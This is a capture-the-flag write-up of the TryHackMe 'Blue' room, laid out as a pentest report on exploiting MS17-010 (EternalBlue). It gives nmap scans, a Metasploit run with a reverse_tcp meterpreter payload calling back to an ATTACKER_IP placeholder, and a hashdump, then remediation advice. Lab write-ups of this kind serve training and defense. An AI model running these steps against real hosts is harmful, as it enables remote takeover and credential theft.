# Blue — TryHackMe

**Category:** Windows Exploitation (EternalBlue) | **Difficulty:** Easy | **Type:** CTF Challenge

---

## 1. Executive Summary

Blue deploys an unpatched Windows 7 host vulnerable to MS17-010 ("EternalBlue"), the SMBv1 remote code execution vulnerability leaked from the NSA toolkit and used in the WannaCry/NotPetya outbreaks. A single Metasploit module yields SYSTEM-level access with no privilege escalation step required.

**Overall risk: Critical** — unauthenticated remote SYSTEM compromise via a well-known, widely-patched CVE (CVE-2017-0144).

## 2. Scope & Methodology
- Service/version enumeration (`nmap`, NSE scripts)
- Vulnerability confirmation (`nmap` SMB vuln scripts)
- Exploitation via Metasploit `eternalblue`
- Post-exploitation: hashdump, flag retrieval

## 3. Technical Walkthrough

### Recon
```bash
nmap -sC -sV -p- <TARGET_IP>
```
Ports 135, 139, 445 (SMB) open; OS fingerprint indicates Windows 7.

### Vulnerability Confirmation
```bash
nmap --script smb-vuln-ms17-010 -p 445 <TARGET_IP>
```
Confirms `VULNERABLE` status for MS17-010.

### Exploitation
```
msfconsole
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS <TARGET_IP>
set LHOST <ATTACKER_IP>
set payload windows/x64/meterpreter/reverse_tcp
run
```
Successful exploitation drops directly into a `meterpreter` session running as `NT AUTHORITY\SYSTEM` — no further privesc needed.

### Post-Exploitation
```
getuid
hashdump
search -f flag*.txt
```
Locates the challenge flags under user profile directories (commonly `Jon`'s desktop and elsewhere).

## 4. Findings

| # | Finding | Severity | CVSS 3.1 |
|---|---|---|---|
| F1 | Unpatched MS17-010 SMBv1 RCE (CVE-2017-0144) | Critical | 9.8 |
| F2 | SMBv1 protocol enabled (deprecated, insecure by design) | High | 8.1 |
| F3 | No network segmentation limiting SMB exposure | Medium | — |

## 5. Remediation
1. Apply MS17-010 patch (or, practically, decommission unsupported Windows 7 hosts).
2. Disable SMBv1 entirely (`Set-SmbServerConfiguration -EnableSMB1Protocol $false`); it has no legitimate reason to run on a modern network.
3. Segment SMB traffic off any externally-reachable network segment; restrict via firewall/host-based rules.
4. Deploy patch management/vulnerability scanning to catch EOL and unpatched hosts proactively.

## 6. Skills Demonstrated
NSE vulnerability scripting, Metasploit exploit module usage against a known CVE, `meterpreter` post-exploitation basics.
